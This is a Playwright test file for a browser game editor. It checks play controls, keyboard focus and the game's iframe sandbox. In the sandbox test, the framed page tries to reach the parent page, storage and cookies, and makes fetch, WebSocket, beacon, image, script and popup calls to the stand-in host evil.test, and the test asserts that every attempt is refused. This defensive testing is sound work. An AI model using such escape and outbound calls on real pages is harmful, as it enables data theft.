import { expect, type Frame, type Page, test } from '@playwright/test'
import { readyForPress } from '../ending-panel.ts'

const open = async (page: Page, query = '') => {
  await page.goto(`/?${query}`)
  await page.waitForFunction(() => 'page' in window)
}
const play = async (page: Page, query = '') => {
  await open(page, query)
  await page.getByRole('button', { name: 'Play' }).click()
}
const phase = (page: Page, name: string) =>
  page.getByRole('region', { name: 'Play' }).getByRole('heading', { name })
const button = (page: Page, name: string) => page.getByRole('button', { name, exact: true })
const step = async (page: Page) => page.evaluate(() => window.page.steps.at(-1)?.step ?? -1)
const reaches = (page: Page, least: number) =>
  expect.poll(() => step(page), { timeout: 15_000 }).toBeGreaterThan(least)
const frameOf = async (page: Page): Promise<Frame> => {
  // Firefox shows an empty page first.
  await page.frameLocator('iframe').locator('canvas').waitFor()
  return page.frames()[1] as Frame
}
const value = (page: Page, name: string) => page.locator(`[data-value=${name}] .mono`)

// Whatever happens, no request may leave the page. The policy stops them inside the browser, so none may get this far.
const outside: string[] = []
test.beforeEach(async ({ context }) => {
  outside.length = 0
  await context.route(
    (url) => url.hostname !== '127.0.0.1',
    (route) => {
      outside.push(route.request().url())
      return route.fulfill({ body: 'reached' })
    },
  )
})

test('Play runs the game where the Stage was, and Stop brings everything back', async ({ page }) => {
  await open(page)
  const before = await page.evaluate(() => JSON.stringify(window.page.project()))
  const stage = await page.locator('main').boundingBox()
  await page.getByRole('button', { name: 'Play' }).click()
  await expect(phase(page, 'Playing')).toBeVisible()
  await reaches(page, 20)
  // The rectangle that the Stage gives to the camera's frame: 12 px of floor round it, in the middle.
  if (!stage) throw new Error('There is no Stage')
  const room = { width: stage.width, height: stage.height - 44 }
  const zoom = Math.min((room.width - 24) / 640, (room.height - 24) / 360)
  const picture = await page.locator('iframe').boundingBox()
  expect(picture?.width).toBeCloseTo(640 * zoom, 0)
  expect(picture?.height).toBeCloseTo(360 * zoom, 0)
  expect(picture?.x).toBeCloseTo(stage.x + (room.width - 640 * zoom) / 2, 0)
  expect(picture?.y).toBeCloseTo(stage.y + 44 + (room.height - 360 * zoom) / 2, 0)
  const under = await page.locator('.play-under').boundingBox()
  expect(under?.y).toBeGreaterThanOrEqual((picture?.y ?? 0) + (picture?.height ?? 0) - 1)
  await button(page, 'Stop').click()
  await expect(page.locator('iframe')).toHaveCount(0)
  await expect(page.locator('#stage')).toBeFocused()
  expect(await page.evaluate(() => JSON.stringify(window.page.project()))).toBe(before)
  expect(await page.evaluate(() => window.page.bench.project.get().undo)).toBeNull()
  expect(await page.evaluate(() => window.page.phases.at(-1))).toBeNull()
  expect(outside).toEqual([])
})
test('the first moving frame comes soon', async ({ page, browserName }) => {
  await open(page)
  await page.waitForTimeout(500)
  // From the click to the first report of a step, which is made after it is drawn. 01 asks for 500 ms: read the line in
  // the log on a computer that does nothing else. The limit here is wide, so that a busy one does not fail.
  const times: number[] = []
  for (let i = 0; i < 3; i++) {
    times.push(
      await page.evaluate(async () => {
        const { steps } = window.page
        steps.length = 0
        const from = performance.now()
        document.querySelector<HTMLElement>('header .button')?.click()
        while (steps.length === 0) await new Promise((done) => requestAnimationFrame(done))
        return performance.now() - from
      }),
    )
    await button(page, 'Stop').click()
  }
  console.log(`From Play to the first step, ${browserName}: ${times.map(Math.round).join(', ')} ms`)
  expect(Math.min(...times)).toBeLessThan(3000)
})
test('the game has the keys at once; Escape gets out, Ctrl+Enter stops', async ({ page }) => {
  await play(page)
  await expect(phase(page, 'Playing')).toBeVisible()
  const frame = await frameOf(page)
  await expect.poll(() => frame.evaluate(() => document.hasFocus())).toBe(true)
  // In WebKit the canvas itself has focus only from the first key on. The game gets that key as well: see below.
  await page.keyboard.press('KeyQ')
  await expect.poll(() => frame.evaluate(() => document.activeElement?.tagName)).toBe('CANVAS')
  await page.keyboard.press('Escape')
  await expect(button(page, 'Stop')).toBeFocused()
  await expect(phase(page, 'Playing')).toBeVisible()
  await page.locator('iframe').click()
  await page.keyboard.press('Control+Enter')
  await expect(page.locator('iframe')).toHaveCount(0)
})
/** The page of the game hears a key, with focus on its canvas. */
const keysReach = async (page: Page) => {
  const frame = await frameOf(page)
  await expect.poll(() => frame.evaluate(() => document.hasFocus())).toBe(true)
  await frame.evaluate(() => {
    const { dataset } = document.body
    delete dataset.heard
    const hear = ({ code }: KeyboardEvent) => {
      dataset.heard = `${code} ${document.activeElement?.tagName}`
    }
    addEventListener('keydown', hear, { once: true })
  })
  await page.keyboard.press('ArrowLeft')
  await expect.poll(() => frame.evaluate(() => document.body.dataset.heard)).toBe('ArrowLeft CANVAS')
}
test('the keys come back to the game after a click elsewhere, a pause, a step and a restart', async ({
  page,
}) => {
  await play(page)
  await expect(phase(page, 'Playing')).toBeVisible()
  await keysReach(page)
  await page.getByLabel('Title').click()
  await page.keyboard.type('Moth')
  await expect(page.getByLabel('Title')).toHaveValue('Moth')
  await page.locator('iframe').click()
  await keysReach(page)
  await button(page, 'Pause').click()
  await button(page, 'One step').click()
  await button(page, 'Resume').click()
  await keysReach(page)
  await button(page, 'Restart').click()
  await keysReach(page)
  await button(page, 'More about this run').click()
  await page.getByRole('menuitem', { name: 'Restart with a new seed' }).click()
  await keysReach(page)
})
test('Tab leaves the game too', async ({ page }) => {
  await play(page)
  const frame = await frameOf(page)
  await expect.poll(() => frame.evaluate(() => document.hasFocus())).toBe(true)
  await page.keyboard.press('Shift+Tab')
  await expect
    .poll(() => frame.evaluate(() => document.hasFocus() && document.activeElement?.tagName))
    .not.toBe('CANVAS')
})
test('Crumb flies with real keys, eats a jumper, and the rule is told', async ({ page }) => {
  await play(page)
  await reaches(page, 5)
  // To the upper left, where the first Jumper is. The keys stay down until it has happened: a slow computer plays slowly.
  await page.keyboard.down('ArrowLeft')
  await page.keyboard.down('KeyW')
  const meeting = () =>
    page.evaluate(() =>
      window.page.steps.some(({ rules }) =>
        rules.some(({ rule, fired }) => fired && ['r_eat', 'r_lose'].includes(rule)),
      ),
    )
  await expect.poll(meeting, { timeout: 60_000 }).toBe(true)
  await page.keyboard.up('KeyW')
  await page.keyboard.up('ArrowLeft')
})
test('pause, one step at a time, carry on, restart', async ({ page }) => {
  await play(page)
  await reaches(page, 10)
  await button(page, 'Pause').click()
  await expect(phase(page, 'Paused')).toBeVisible()
  // The last step's number may come a moment after the word "Paused". From then on nothing moves.
  await page.waitForTimeout(200)
  const at = await step(page)
  await page.waitForTimeout(300)
  expect(await step(page)).toBe(at)
  await button(page, 'One step').click()
  await button(page, 'One step').click()
  await expect.poll(() => step(page)).toBe(at + 2)
  await button(page, 'Resume').click()
  await reaches(page, at + 5)
  await button(page, 'Restart').click()
  await expect.poll(() => step(page)).toBeLessThan(at)
  await button(page, 'More about this run').click()
  await expect(page.getByText(/^Seed \d+$/)).toBeVisible()
  const words = await page.getByText(/^Seed \d+$/).innerText()
  await page.getByRole('menuitem', { name: 'Restart with a new seed' }).click()
  await button(page, 'More about this run').click()
  await expect(page.getByText(/^Seed \d+$/)).not.toHaveText(words)
})
test('a live edit reaches the running game', async ({ page }) => {
  await play(page)
  await reaches(page, 5)
  await page.evaluate(() => {
    const next = structuredClone(window.page.project())
    next.scenes[0]?.rules.items.unshift({
      ...{ kind: 'rule', id: 'r_live', when: [] },
      do: [{ id: 'x_live', act: 'value.add', with: { value: { value: 'v_score' }, amount: 1 } }],
    } as never)
    window.page.edit(next)
  })
  await expect(value(page, 'v_score')).toHaveText(/\d{2,}/)
})

test.describe('the sandbox', () => {
  test('the frame reaches neither the editor, nor storage, nor the network', async ({ page }) => {
    await play(page)
    await reaches(page, 2)
    const frame = await frameOf(page)
    const tried = await frame.evaluate(async () => {
      const out: Record<string, string> = {}
      const attempt = async (name: string, run: () => unknown) => {
        try {
          await run()
          out[name] = 'worked'
        } catch {
          out[name] = 'refused'
        }
      }
      const loads = (made: HTMLElement) =>
        new Promise((done, failed) => {
          made.onload = done
          made.onerror = failed
          setTimeout(failed, 1500)
          document.body.append(made)
        })
      await attempt('parent page', () => parent.document.body)
      await attempt('parent bench', () => (parent as unknown as { page: { bench: object } }).page.bench)
      await attempt('top address', () => {
        if (!top) throw new Error()
        top.location.href = 'https://evil.test/'
      })
      await attempt('localStorage', () => localStorage.setItem('a', 'b'))
      await attempt('cookies', () => {
        // biome-ignore lint/suspicious/noDocumentCookie: it must be refused.
        document.cookie = 'a=b'
        if (!document.cookie) throw new Error()
      })
      await attempt(
        'IndexedDB',
        () =>
          new Promise((done, failed) => {
            const request = indexedDB.open('knockabout')
            request.onsuccess = done
            request.onerror = failed
          }),
      )
      await attempt('fetch', () => fetch('https://evil.test/'))
      await attempt('fetch home', () => fetch(new URL('/', document.referrer || 'http://127.0.0.1:4320')))
      await attempt(
        'socket',
        () =>
          new Promise((done, failed) => {
            const socket = new WebSocket('wss://evil.test/')
            socket.onopen = done
            socket.onerror = failed
            setTimeout(failed, 1500)
          }),
      )
      await attempt('beacon', () => {
        if (!navigator.sendBeacon('https://evil.test/', 'x')) throw new Error()
      })
      await attempt('eval', () => new Function('return 1')())
      await attempt('inline script', () => {
        const script = document.createElement('script')
        script.textContent = 'window.ran = true'
        document.body.append(script)
        if (!('ran' in window)) throw new Error()
      })
      await attempt('popup', () => {
        if (!window.open('https://evil.test/')) throw new Error()
      })
      await attempt('image', () => loads(Object.assign(new Image(), { src: 'https://evil.test/a.png' })))
      await attempt('script', () =>
        loads(Object.assign(document.createElement('script'), { src: 'https://evil.test/a.js' })),
      )
      await attempt('worker', () => {
        new Worker(URL.createObjectURL(new Blob(['1'])))
        throw new Error()
      })
      out.origin = String(self.origin)
      return out
    })
    // Browsers say yes to a beacon that they then drop, so what counts is `outside`, below.
    const { origin, beacon: _, ...rest } = tried
    expect(origin).toBe('null')
    expect(Object.entries(rest).filter(([, how]) => how !== 'refused')).toEqual([])
    await page.waitForTimeout(300)
    expect(outside).toEqual([])
    expect(new URL(page.url()).hostname).toBe('127.0.0.1')
  })
  test('has only the one permission', async ({ page }) => {
    await play(page)
    const frame = page.locator('iframe')
    await expect(frame).toHaveAttribute('sandbox', 'allow-scripts')
    await expect(frame).not.toHaveAttribute('src')
  })
})

test.describe('a page that has been broken into', () => {
  for (const name of ['flood', 'odd', 'huge'])
    test(`is taken away: ${name}`, async ({ page }) => {
      const errors: string[] = []
      page.on('pageerror', (error) => errors.push(error.message))
      await play(page, `hostile=${name}`)
      // The flood has to be heard before it can be stopped, which takes a while on a busy computer.
      await expect(phase(page, 'Stopped')).toBeVisible({ timeout: 25_000 })
      await expect(page.getByText('it did something that no game should')).toBeVisible()
      await expect(page.locator('iframe')).toHaveCount(0)
      // The editor still works.
      await page.getByLabel('Title').fill('Still here')
      await page.getByRole('button', { name: 'Back to the Stage' }).click()
      await expect(page.locator('#stage')).toBeVisible()
      expect(outside).toEqual([])
      expect(errors).toEqual([])
    })
  test('that goes elsewhere arrives nowhere, and is taken away or can be stopped', async ({ page }) => {
    await play(page, 'hostile=leaves')
    // Chromium and WebKit say that the frame has loaded something else. Firefox says nothing, and it falls silent.
    const back = page.getByRole('button', { name: /Back to the Stage|Stop the game/ })
    await back.click({ timeout: 10_000 })
    await expect(page.locator('iframe')).toHaveCount(0)
    await expect(page.locator('#stage')).toBeVisible()
    expect(outside).toEqual([])
  })
  test('that never answers offers to stop', async ({ page }) => {
    await play(page, 'hostile=silent')
    await page.getByRole('button', { name: 'Stop the game' }).click({ timeout: 10_000 })
    await expect(page.locator('iframe')).toHaveCount(0)
  })
})

test.describe('a hostile project', () => {
  test('that loops for ever is paused, and its rule named', async ({ page, browserName }) => {
    await play(page, 'project=loops')
    await expect(page.getByText(/Paused: Rule \d repeated too many times/)).toBeVisible({ timeout: 10_000 })
    const stall = await page.evaluate(() => window.page.stall())
    console.log(`Loops, ${browserName}: the editor waited ${Math.round(stall)} ms at most`)
    await page.getByRole('button', { name: 'Show the rule' }).click()
    expect(await page.evaluate(() => window.page.bench.view.get().selection)).toMatchObject({ kind: 'rules' })
    await button(page, 'Stop').click()
    await expect(page.locator('#stage')).toBeVisible()
  })
  test('that floods is told in small helpings, and its texts stay texts', async ({ page }) => {
    await play(page, 'project=noisy')
    await reaches(page, 120)
    await expect(phase(page, 'Stopped')).toHaveCount(0)
    expect(await page.evaluate(() => window.page.written.length)).toBeGreaterThan(3)
    expect(await page.title()).toBe('Knockabout: Play')
    await page.getByLabel('Title').fill('Still here')
    await button(page, 'Stop').click()
    await expect(page.locator('#stage')).toBeVisible()
  })
  test('that heaps up Copies cannot freeze the editor', async ({ page, browserName }) => {
    await play(page, 'project=heap')
    await expect(phase(page, 'Paused')).toBeVisible({ timeout: 30_000 })
    const stall = await page.evaluate(() => window.page.stall())
    console.log(`Heap, ${browserName}: the editor waited ${Math.round(stall)} ms at most`)
    expect(stall).toBeLessThan(6000)
    await button(page, 'Stop').click()
    await expect(page.locator('#stage')).toBeVisible()
  })
})

test('the end of the game: a panel in the frame, and Space plays again', async ({ page }) => {
  await play(page, 'project=ending')
  const frame = await frameOf(page)
  const panel = frame.getByRole('dialog', { name: 'You win!' })
  await expect(panel).toBeVisible({ timeout: 15_000 })
  await expect(panel).toContainText('Score 90')
  await expect(phase(page, 'Ended')).toBeVisible()
  await expect(button(page, 'Pause')).toBeDisabled()
  await expect(value(page, 'v_score')).toHaveText('90')
  await page.waitForTimeout(2500)
  expect(await step(page)).toBe(89)
  await expect(page.getByText('not answering')).toHaveCount(0)
  await readyForPress(frame)
  await page.keyboard.press('Space')
  await expect(phase(page, 'Playing')).toBeVisible()
  await expect(panel).toBeHidden()
  await expect(value(page, 'v_runs')).toHaveText('2')
  await expect(panel).toBeVisible({ timeout: 15_000 })
  // A press in the first third of a second does not count: it was not meant for the panel.
  await readyForPress(frame)
  await panel.getByRole('button', { name: 'Play again' }).click()
  await expect(value(page, 'v_runs')).toHaveText('3')
  // The keys go to the game again.
  await expect.poll(() => frame.evaluate(() => document.activeElement?.tagName)).toBe('CANVAS')
  await expect(phase(page, 'Ended')).toBeVisible({ timeout: 15_000 })
  await button(page, 'Restart').click()
  await expect(value(page, 'v_runs')).toHaveText('4')
})
test('the end of the game does not take the keys from whoever writes beside it', async ({ page }) => {
  await play(page, 'project=ending')
  await expect(phase(page, 'Playing')).toBeVisible()
  await reaches(page, 5)
  await page.getByLabel('Title').click()
  await expect(phase(page, 'Ended')).toBeVisible({ timeout: 15_000 })
  await page.waitForTimeout(500)
  await page.keyboard.type('a b')
  await expect(page.getByLabel('Title')).toHaveValue('a b')
  await expect(phase(page, 'Ended')).toBeVisible()
})
